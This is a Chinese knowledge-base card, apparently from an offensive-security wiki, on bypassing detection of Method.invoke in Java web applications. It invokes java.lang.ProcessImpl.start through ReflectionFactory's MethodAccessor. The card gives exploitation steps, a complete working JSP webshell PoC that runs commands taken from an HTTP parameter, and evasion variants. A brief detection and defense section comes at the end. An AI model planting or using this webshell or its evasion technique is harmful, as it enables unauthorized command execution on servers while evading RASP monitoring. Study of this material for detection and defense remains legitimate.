---
id: web-java-rce-methodaccessor-invoke-processimpl-reflection-bypass
title: 绕过 Method.invoke 检测：用 ReflectionFactory.newMethodAccessor 的 MethodAccessor.invoke 反射调用 ProcessImpl.start 执行命令
type: scenario
domain: web
path: web/java/rce
technique: methodaccessor-invoke-processimpl-reflect-bypass
tags:
- java
- jsp
- webshell
- reflect
- methodaccessor
- processimpl
- rasp-bypass
- detections
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1011
  verified_at: '2026-12-09T22:24:11+08:00'
  notes: 已对照原文核对（7393 第9节）：原文 ReflectionFactory.GetReflectionFactoryAction + newMethodAccessor(method) + MethodAccessor.invoke 调 ProcessImpl.start(String[], Map, String, Redirect[], boolean)，参数数组 {cmd.split, null, null, null, false}；卡片机制与参数约定一致。注意原文代码示例写的是 methodAccessor.invoke(null, null)（未传实参，按其方法签名会抛 wrong number of arguments，疑为原文笔误或排版遗漏），卡片 PoC 改为正确传 args，属合理修正，读者应以卡片为准。路径 web/java/rce 合法、无来源字段。dedup 最近候选为 ProcessImpl 构造器反射卡（0.24）与沙箱 checkExec 绕过卡（0.20），均为不同 invoke 路径或不同场景，MethodAccessor 特化未被覆盖，非同链。
url: /docs/web/java/rce/web-java-rce-methodaccessor-invoke-processimpl-reflection-bypass/
draft: false
kb_aliases:
- MethodAccessor.invoke webshell
- ReflectionFactory newMethodAccessor
- 绕过 Method.invoke 检测
- sun.reflect.MethodAccessor
- ProcessImpl start 反射执行
---

## 一句话结论

当防护设备/RASP 专门检测并拦截 `Method.invoke` 时，可用 `ReflectionFactory.newMethodAccessor(method)` 取得 JDK 内部的 `sun.reflect.MethodAccessor` 对象，再调用其 `invoke` 执行同一个反射调用；方法本身仍是 `java.lang.ProcessImpl#start`，命令参数经 `String[]` 传入，效果与 `Method.invoke` 相同但调用点变为 `MethodAccessor.invoke`，绕过只盯 `Method.invoke` 字样的检测规则。

## 原理

- **两条反射调用路径**：`Method.invoke` 内部会经 `MethodAccessor`（Java 版/本地版实现）完成真正的调用；`sun.reflect.ReflectionFactory.newMethodAccessor(Method)` 可直接生成/取得该 accessor，攻击者手动调用 `methodAccessor.invoke(obj, args)` 即复用同一机制，而不经过 `Method.invoke` 这一入口。
- **目标方法**：`java.lang.ProcessImpl.start(String[] cmd, Map env, String dir, ProcessBuilder.Redirect[] redirects, boolean redirectErrorStream)` 是 JDK 创建进程的内部方法（Linux 下由 `forkAndExec` 支撑），反射调用并 `setAccessible(true)` 即可执行命令。
- **参数约定**：`start` 的五个参数分别为命令数组、环境变量、工作目录、重定向数组与错误流合并标志；accessor 的 `invoke` 第一个参数为方法接收者（静态方法传 null），第二个参数是 Object[] 形式的实参。
- **检测绕过点**：静态特征扫描通常匹配 `Method.invoke`、`Runtime.exec`、`ProcessBuilder.start`；用 `MethodAccessor.invoke` 调用私有 `ProcessImpl.start`，既不出现前两者，JDK 内部方法名也不常见于规则库；但运行时 hook（如监控 `ProcessImpl.start` 或 `fork`）仍能发现。
- **获取 ReflectionFactory**：`AccessController.doPrivileged(new sun.reflect.ReflectionFactory.GetReflectionFactoryAction())` 或直接 `ReflectionFactory.getReflectionFactory()`（不同 JDK 版本 API 略异）。

## 触发条件

- JDK 8 环境（`sun.reflect.ReflectionFactory`/`MethodAccessor` 可访问；高版本模块化后需 `--add-opens` 或类已移除，链受限）。
- 攻击者掌握 JSP webshell 或任意 Java 代码执行入口，并能在其中运行反射代码。
- 目标防护只做字符串/字节码特征层面的 `Method.invoke` 拦截，未对 `ProcessImpl.start`/进程创建做运行时监控。
- 命令参数可控（如 `request.getParameter`）。

## 利用步骤

1. 编写 JSP（或等价 Java 代码）：`Class.forName("java.lang.ProcessImpl")`，`getDeclaredMethod("start", String[].class, Map.class, String.class, ProcessBuilder.Redirect[].class, boolean.class)`，`setAccessible(true)`。
2. 用 `ReflectionFactory` 的 `GetReflectionFactoryAction`（或 `getReflectionFactory()`）取得工厂，`newMethodAccessor(method)` 得到 `MethodAccessor`。
3. 构造实参数组 `{cmd.split(" "), null, null, null, false}`，调用 `methodAccessor.invoke(null, args)` 得到 `Process`。
4. 读取 `process.getInputStream()`，把命令输出写回 HTTP 响应。
5. 若目标还拦 `String[]` 命令形态，可改传 `ProcessBuilder` 参数或把命令写进临时文件由 shell 读取。

## PoC

```jsp
<%@ page import="java.lang.reflect.*, java.util.*, java.io.*, sun.reflect.*, java.security.AccessController" %>
<%!
  public static class H {
    public static final Class<?> CLZ;
    static { try { CLZ = Class.forName("java.lang.ProcessImpl"); } catch (Exception e) { throw new RuntimeException(e); } }
  }
%>
<%
  String cmd = request.getParameter("cmd");
  Object[] args = new Object[]{ cmd.split(" "), null, null, null, false };
  Method m = H.CLZ.getDeclaredMethod("start", String[].class, Map.class, String.class, ProcessBuilder.Redirect[].class, boolean.class);
  m.setAccessible(true);
  ReflectionFactory rf = AccessController.doPrivileged(new ReflectionFactory.GetReflectionFactoryAction());
  MethodAccessor accessor = rf.newMethodAccessor(m);
  Process p = (Process) accessor.invoke(null, args);
  BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
  StringBuilder b = new StringBuilder(); String line;
  while ((line = r.readLine()) != null) b.append(line).append("\n");
  if (b.length() > 0) response.getOutputStream().write(b.toString().getBytes());
%>
```

## 变体与关联

- 变体：目标方法可换成任意私有/受保护方法（如 `UNIXProcess.forkAndExec`、`ProcessBuilder.start` 的反射包装）；accessor 也可缓存复用。
- 变体：若 `ReflectionFactory` 被限制，可用 `MethodHandles.Lookup`/`VarHandle` 等替代反射入口（高版本 JDK 更常见）。
- 关联：[[web-java-rce-jsp-javac-runtime-compile-class-webshell]]、[[web-java-classloader-nashorn-scriptloader-installclass-webshell]]（同文其他无文件执行姿势）；[[web-java-rce-processimpl-constructor-reflect-exec]]（直接反射 `ProcessImpl` 构造器的相近手法）。
- 边界：JDK 模块化/强封装、`SecurityManager` 禁止 `setAccessible`、或 RASP 监控进程创建 API 时失效。

## 检测与防御

- 检测：JSP/字节码中出现 `sun.reflect.MethodAccessor`、`ReflectionFactory.newMethodAccessor`、`ProcessImpl.start` 与 `setAccessible` 组合；运行时监控 `ProcessImpl.start`/`fork` 的调用来源非业务类；响应中出现命令输出特征。
- 防御：升级 JDK 并启用强封装/模块限制；RASP 由字符串特征升级为行为检测（进程创建、反射调用链）；上传目录禁 JSP 执行；对 webshell 做源码与字节码双维检测。
